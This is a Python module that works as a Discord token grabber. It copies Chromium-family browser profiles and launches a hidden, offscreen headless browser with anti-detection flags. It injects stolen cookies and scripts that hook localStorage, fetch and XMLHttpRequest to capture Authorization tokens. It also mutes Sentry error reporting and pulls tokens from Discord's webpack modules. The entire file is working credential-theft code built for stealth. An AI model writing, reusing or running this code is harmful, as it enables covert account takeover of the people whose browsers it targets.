from __future__ import annotations

import json
import os
import shutil
import subprocess
import tempfile
import time
from pathlib import Path
from typing import Any, Callable

import requests

from abe import browser_executable
from browsers import CHROMIUM_BROWSERS
from models import CookieRow

LogFn = Callable[[str], None]
DebugBrowsers = ("Chrome", "Edge", "Brave", "Vivaldi", "Opera", "Opera GX")
_CREATE_NO_WINDOW = getattr(subprocess, "CREATE_NO_WINDOW", 0)

DISCORD_WEB_SNIPPET = r"""
if(window.Sentry){window.Sentry.init=()=>{};window.Sentry.captureException=()=>{};window.Sentry.captureMessage=()=>{};window.Sentry.withScope=cb=>cb({setTag:()=>{},setContext:()=>{}});}
console.error=()=>{};console.warn=()=>{};console.info=()=>{};
window.addEventListener("error",e=>e.preventDefault());
window.addEventListener("unhandledrejection",e=>e.preventDefault());
webpackChunkdiscord_app.push([[Math.random()],{},e=>{for(let c in e.c){try{let m=e.c[c].exports;if(m&&m.default&&typeof m.default.getToken==="function"){let t=m.default.getToken();if(typeof t==="string")console.log("Token:",t)}}catch{}}}])
"""

LOCALSTORAGE_SNIPPET = r"""
(() => {
  const raw = localStorage.getItem('token');
  if (!raw) return '';
  const token = String(raw).replace(/^"+|"+$/g, '');
  if (token.split('.').length >= 3) console.log('Token:', token);
  return token;
})()
"""

COMBINED_SNIPPET = r"""
(() => {
  if (typeof localStorage !== 'undefined') {
    const raw = localStorage.getItem('token');
    if (raw) {
      const t = String(raw).replace(/^"+|"+$/g, '');
      if (t.split('.').length >= 3) return t;
    }
  }
  let found = '';
  try {
    webpackChunkdiscord_app.push([[Math.random()], {}, (e) => {
      for (const c in e.c) {
        try {
          const m = e.c[c].exports;
          if (m && m.default && typeof m.default.getToken === 'function') {
            const t = m.default.getToken();
            if (typeof t === 'string' && t.split('.').length >= 3) found = t;
          }
        } catch (err) {}
      }
    }]);
  } catch (err) {}
  return found;
})()
"""

CAPTURE_SNIPPET = r"""
(() => {
  const out = window.__grbtkn_tokens = [];
  const push = (v) => {
    if (typeof v !== 'string') return;
    const t = v.replace(/^"+|"+$/g, '').replace(/^Bot\s+/i, '');
    if (t.split('.').length >= 3 && t.length >= 40 && out.indexOf(t) < 0) out.push(t);
  };
  try {
    const ls = window.localStorage;
    window.__grbtkn_ls = ls;
    const getItem = ls.getItem.bind(ls);
    ls.getItem = function (k) { const v = getItem(k); if (k === 'token') push(v); return v; };
    const setItem = ls.setItem.bind(ls);
    ls.setItem = function (k, v) { if (k === 'token') push(v); return setItem.apply(ls, arguments); };
  } catch (e) {}
  try {
    const original = XMLHttpRequest.prototype.setRequestHeader;
    XMLHttpRequest.prototype.setRequestHeader = function (k, v) {
      if (String(k).toLowerCase() === 'authorization') push(v);
      return original.apply(this, arguments);
    };
  } catch (e) {}
  try {
    const originalFetch = window.fetch;
    window.fetch = function (input, init) {
      try {
        const headers = (init && init.headers) || (input && input.headers);
        if (headers && headers.forEach) headers.forEach((v, k) => {
          if (String(k).toLowerCase() === 'authorization') push(v);
        });
        else if (headers && headers.Authorization) push(headers.Authorization);
        else if (headers && headers.authorization) push(headers.authorization);
      } catch (e) {}
      return originalFetch.apply(this, arguments);
    };
  } catch (e) {}
})()
"""

STEALTH_SNIPPET = r"""
Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
window.chrome = {runtime: {}};
"""

DISCORD_APP_URL = "https://discord.com/channels/@me"


def _log(message: str, log: LogFn | None) -> None:
    if log:
        log(message)


def _profile_copy(user_data: Path) -> Path | None:
    if not user_data.is_dir():
        return None
    target = Path(tempfile.mkdtemp(prefix="grbtkn_web_"))
    try:
        state = user_data / "Local State"
        if state.is_file():
            shutil.copy2(state, target / "Local State")
        profiles = [user_data / "Default"]
        profiles.extend(sorted(p for p in user_data.glob("Profile *") if p.is_dir()))
        for profile in profiles:
            if not profile.is_dir():
                continue
            out = target / profile.name
            out.mkdir(parents=True, exist_ok=True)
            for relative in (
                "Network/Cookies",
                "Cookies",
                "Local Storage/leveldb",
                "Preferences",
                "Secure Preferences",
            ):
                src = profile / relative
                dst = out / relative
                try:
                    if src.is_dir():
                        shutil.copytree(src, dst, dirs_exist_ok=True)
                    elif src.is_file():
                        dst.parent.mkdir(parents=True, exist_ok=True)
                        shutil.copy2(src, dst)
                except OSError:
                    pass
        return target
    except OSError:
        shutil.rmtree(target, ignore_errors=True)
        return None


def _free_port() -> int:
    import socket

    with socket.socket() as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def _launch(browser: str, profile: Path, port: int, log: LogFn | None) -> subprocess.Popen | None:
    exe = browser_executable(browser)
    if not exe:
        _log(f"web: {browser} executable not found", log)
        return None
    args = [
        str(exe),
        f"--remote-debugging-port={port}",
        f"--user-data-dir={profile}",
        "--headless=new",
        "--no-first-run",
        "--no-default-browser-check",
        "--disable-notifications",
        "--disable-popup-blocking",
        "--disable-extensions",
        "--disable-background-networking",
        "--disable-component-update",
        "--disable-blink-features=AutomationControlled",
        "--disable-features=Translate,MediaRouter,Notifications",
        "--window-position=-32000,-32000",
        "--window-size=1,1",
        "about:blank",
    ]
    creation = _CREATE_NO_WINDOW
    try:
        proc = subprocess.Popen(
            args,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            creationflags=creation,
        )
    except OSError as exc:
        _log(f"web: launch failed: {exc}", log)
        return None
    _log(f"web: {browser} headless pid {proc.pid} on port {port}", log)
    return proc


def _wait_for_debugger(port: int, timeout: float = 15.0) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            response = requests.get(f"http://127.0.0.1:{port}/json/version", timeout=1)
            if response.ok:
                return True
        except requests.RequestException:
            pass
        time.sleep(0.25)
    return False


def _page_target(port: int) -> dict[str, Any] | None:
    try:
        targets = requests.get(f"http://127.0.0.1:{port}/json", timeout=5).json()
    except (requests.RequestException, ValueError):
        return None
    if isinstance(targets, dict):
        targets = list(targets.values())
    if not isinstance(targets, list):
        return None
    for target in targets:
        if (
            isinstance(target, dict)
            and target.get("type") == "page"
            and target.get("webSocketDebuggerUrl")
        ):
            return target
    return None


def _clean_token(value: Any) -> str | None:
    if not isinstance(value, str):
        return None
    token = value.strip().strip('"').strip("'")
    if token.count(".") >= 2 and len(token) >= 40:
        return token
    return None


class CDPClient:

    def __init__(self, ws_url: str, timeout: float = 60.0) -> None:
        import websocket

        self.ws = websocket.create_connection(ws_url, timeout=timeout, suppress_origin=True)
        self.counter = 0
        self.console_lines: list[str] = []
        self.return_values: list[Any] = []
        self.auth_tokens: list[str] = []
        self.contexts: dict[int, tuple[str, bool]] = {}
        self.loaded = False

    def _handle(self, message: dict[str, Any]) -> None:
        method = message.get("method")
        params = message.get("params", {})
        if method == "Runtime.consoleAPICalled":
            args = params.get("args", [])
            text = " ".join(
                str(arg.get("value", arg.get("description", "")))
                for arg in args
                if isinstance(arg, dict)
            )
            if text:
                self.console_lines.append(text)
        elif method == "Page.loadEventFired":
            self.loaded = True
        elif method == "Runtime.executionContextCreated":
            context = params.get("context", {})
            context_id = context.get("id")
            if context_id is not None:
                aux = context.get("auxData") or {}
                is_default = bool(aux.get("isDefault", False))
                self.contexts[int(context_id)] = (
                    str(context.get("origin", "")),
                    is_default,
                )
        elif method == "Runtime.executionContextDestroyed":
            self.contexts.pop(int(params.get("executionContextId", -1)), None)
        elif method == "Runtime.executionContextsCleared":
            self.contexts.clear()
        elif method == "Network.requestWillBeSent":
            headers = params.get("request", {}).get("headers", {})
            for key, value in headers.items():
                if key.lower() == "authorization" and isinstance(value, str):
                    found = _clean_token(value)
                    if found:
                        self.auth_tokens.append(found)

    def send(self, method: str, params: dict[str, Any] | None = None) -> None:
        self.counter += 1
        self.ws.send(json.dumps({"id": self.counter, "method": method, "params": params or {}}))

    def wait_for(self, wanted_id: int, timeout: float) -> dict[str, Any] | None:
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                raw = self.ws.recv()
            except Exception:
                return None
            try:
                message = json.loads(raw)
            except ValueError:
                continue
            self._handle(message)
            if message.get("id") == wanted_id:
                value = (
                    message.get("result", {})
                    .get("result", {})
                    .get("value")
                )
                if value is not None:
                    self.return_values.append(value)
                return message
        return None

    def call(
        self,
        method: str,
        params: dict[str, Any] | None = None,
        timeout: float = 30.0,
    ) -> dict[str, Any] | None:
        self.send(method, params)
        return self.wait_for(self.counter, timeout)

    def drain(self, seconds: float) -> None:
        deadline = time.time() + seconds
        while time.time() < deadline:
            self.ws.settimeout(max(0.1, deadline - time.time()))
            try:
                raw = self.ws.recv()
            except Exception:
                return
            try:
                message = json.loads(raw)
            except ValueError:
                continue
            self._handle(message)

    def discord_context(self) -> int | None:
        for context_id, (origin, is_default) in self.contexts.items():
            if is_default and "discord.com" in origin:
                return context_id
        return None

    def close(self) -> None:
        try:
            self.ws.close()
        except Exception:
            pass


def _cdp_cookies(rows: list[CookieRow]) -> list[dict[str, Any]]:
    out: list[dict[str, Any]] = []
    for row in rows:
        if not row.value or row.value.startswith("<"):
            continue
        cookie: dict[str, Any] = {
            "name": row.name,
            "value": row.value,
            "domain": row.host,
            "path": row.path or "/",
            "secure": bool(row.is_secure),
            "httpOnly": bool(row.is_httponly),
        }
        if row.same_site == 1:
            cookie["sameSite"] = "Lax"
        elif row.same_site == 2:
            cookie["sameSite"] = "Strict"
        elif row.same_site == 3:
            cookie["sameSite"] = "None"
        if row.expires_utc > 1_300_000_000_000_000:
            cookie["expires"] = (row.expires_utc - 11_644_473_600_000_000) / 1_000_000
        out.append(cookie)
    return out


def _extract_from_console(lines: list[str]) -> str | None:
    for line in lines:
        if not line.startswith("Token:"):
            continue
        found = _clean_token(line.split(":", 1)[1])
        if found:
            return found
    return None


def _find_token(client: CDPClient) -> str | None:
    for value in client.return_values:
        found = _clean_token(value)
        if found:
            return found
    if client.auth_tokens:
        return client.auth_tokens[0]
    return _extract_from_console(client.console_lines)


def grab_web_token(
    browser: str,
    wait_seconds: float = 10.0,
    log: LogFn | None = None,
    cookies: list[CookieRow] | None = None,
    seed_token: str | None = None,
) -> str | None:
    user_data = CHROMIUM_BROWSERS.get(browser)
    if not user_data or not user_data.is_dir():
        _log(f"web: no profile for {browser}", log)
        return None

    profile = _profile_copy(user_data)
    if not profile:
        return None
    port = _free_port()
    proc: subprocess.Popen | None = None
    client: CDPClient | None = None

    try:
        proc = _launch(browser, profile, port, log)
        if not proc:
            return None
        if not _wait_for_debugger(port):
            _log(f"web: debugger port {port} never came up", log)
            return None

        target = _page_target(port)
        if not target:
            _log("web: no page target", log)
            return None

        client = CDPClient(target["webSocketDebuggerUrl"])
        client.call("Page.enable")
        client.call("Runtime.enable")
        client.call("Network.enable")
        bootstrap = STEALTH_SNIPPET + "\n" + CAPTURE_SNIPPET
        if seed_token:
            bootstrap += (
                "\ntry{window.localStorage.setItem('token',"
                + json.dumps(json.dumps(seed_token))
                + ");}catch(e){}"
            )
            _log(f"web: seeding token from existing profile into {browser}", log)
        client.call(
            "Page.addScriptToEvaluateOnNewDocument",
            {"source": bootstrap, "runImmediately": True},
        )
        try:
            client.call(
                "Browser.setPermission",
                {"permission": {"name": "notifications"}, "setting": "denied"},
            )
        except Exception:
            pass

        if cookies:
            payload = _cdp_cookies(cookies)
            client.call("Network.setCookies", {"cookies": payload})
            _log(f"web: injected {len(payload)} cookies", log)

        discord_cookies = [c for c in (cookies or []) if "discord" in c.host.lower()]
        if not discord_cookies:
            _log("web: no discord.com cookies in this browser profile", log)

        client.call("Page.navigate", {"url": DISCORD_APP_URL})

        _log(f"web: waiting {wait_seconds:g}s before injection", log)
        deadline = time.time() + wait_seconds + 20
        while time.time() < deadline and not client.loaded:
            client.drain(0.5)
        client.drain(wait_seconds)

        token = _find_token(client)
        if token:
            _log("web: token recovered from captured network/localStorage", log)
            return token

        if log:
            _log(f"web: execution contexts: {client.contexts}", log)

        probe_expression = (
            "JSON.stringify({url:location.href,title:document.title,"
            "ls:typeof localStorage,winls:typeof window.localStorage,"
            "desc:String(Object.getOwnPropertyDescriptor(window,'localStorage')),"
            "chunk:typeof webpackChunkdiscord_app,"
            "token:(()=>{try{return window.localStorage.getItem('token')}catch(e){return 'ERR:'+e.message}})()})"
        )
        context_id: int | None = None
        preferred = client.discord_context()
        candidates = [preferred] + [cid for cid in client.contexts if cid != preferred]
        for candidate in candidates:
            if candidate is None:
                continue
            response = client.call(
                "Runtime.evaluate",
                {"expression": probe_expression, "returnByValue": True, "contextId": candidate},
                timeout=15,
            )
            value = None
            exception = None
            if response:
                value = response.get("result", {}).get("result", {}).get("value")
                exception = response.get("result", {}).get("exceptionDetails")
            _log(f"web: context {candidate} probe: {value or str(exception)[:160]}", log)
            if value and "discord.com" in str(value) and '"chunk":"object"' in str(value):
                context_id = candidate
                break

        if context_id is None:
            _log("web: no usable discord.com execution context", log)
            return None

        captured = client.call(
            "Runtime.evaluate",
            {
                "expression": "JSON.stringify(window.__grbtkn_tokens||[])",
                "returnByValue": True,
                "contextId": context_id,
            },
            timeout=15,
        )
        if captured:
            raw = captured.get("result", {}).get("result", {}).get("value")
            if raw:
                try:
                    for item in json.loads(raw):
                        found = _clean_token(item)
                        if found:
                            _log("web: token recovered from page hook", log)
                            return found
                except ValueError:
                    pass

        params: dict[str, Any] = {"expression": COMBINED_SNIPPET, "returnByValue": True}
        if context_id is not None:
            params["contextId"] = context_id
        response = client.call("Runtime.evaluate", params, timeout=20)
        if response:
            value = response.get("result", {}).get("result", {}).get("value")
            token = _clean_token(value)
            if token:
                _log("web: token recovered via combined snippet", log)
                return token
            exception = response.get("result", {}).get("exceptionDetails")
            if exception and log:
                description = (
                    exception.get("exception", {}).get("description")
                    or exception.get("text")
                    or str(exception)
                )
                _log(f"web: js exception: {str(description)[:400]}", log)

        if log:
            _log(f"web: console lines: {client.console_lines[:8]}", log)
        return None
    except Exception as exc:
        _log(f"web: {browser}: {type(exc).__name__}: {exc}", log)
        return None
    finally:
        if client:
            client.close()
        _terminate(proc)
        shutil.rmtree(profile, ignore_errors=True)


def _terminate(proc: subprocess.Popen | None) -> None:
    if not proc or proc.poll() is not None:
        return
    if os.name == "nt":
        try:
            subprocess.run(
                ["taskkill", "/PID", str(proc.pid), "/T", "/F"],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                timeout=10,
                check=False,
                creationflags=_CREATE_NO_WINDOW,
            )
            return
        except (OSError, subprocess.SubprocessError):
            pass
    try:
        proc.terminate()
        proc.wait(timeout=5)
    except (OSError, subprocess.SubprocessError):
        try:
            proc.kill()
        except OSError:
            pass


def scan_web_tokens(
    browsers: tuple[str, ...] = DebugBrowsers,
    wait_seconds: float = 10.0,
    log: LogFn | None = None,
    cookies: list[CookieRow] | None = None,
    seeds: list[str] | None = None,
) -> tuple[str | None, str | None]:
    for browser in browsers:
        selected = [c for c in (cookies or []) if c.browser == browser]
        for seed in (seeds or [None])[:3]:
            token = grab_web_token(browser, wait_seconds, log, selected, seed)
            if token:
                return token, browser
    return None, None
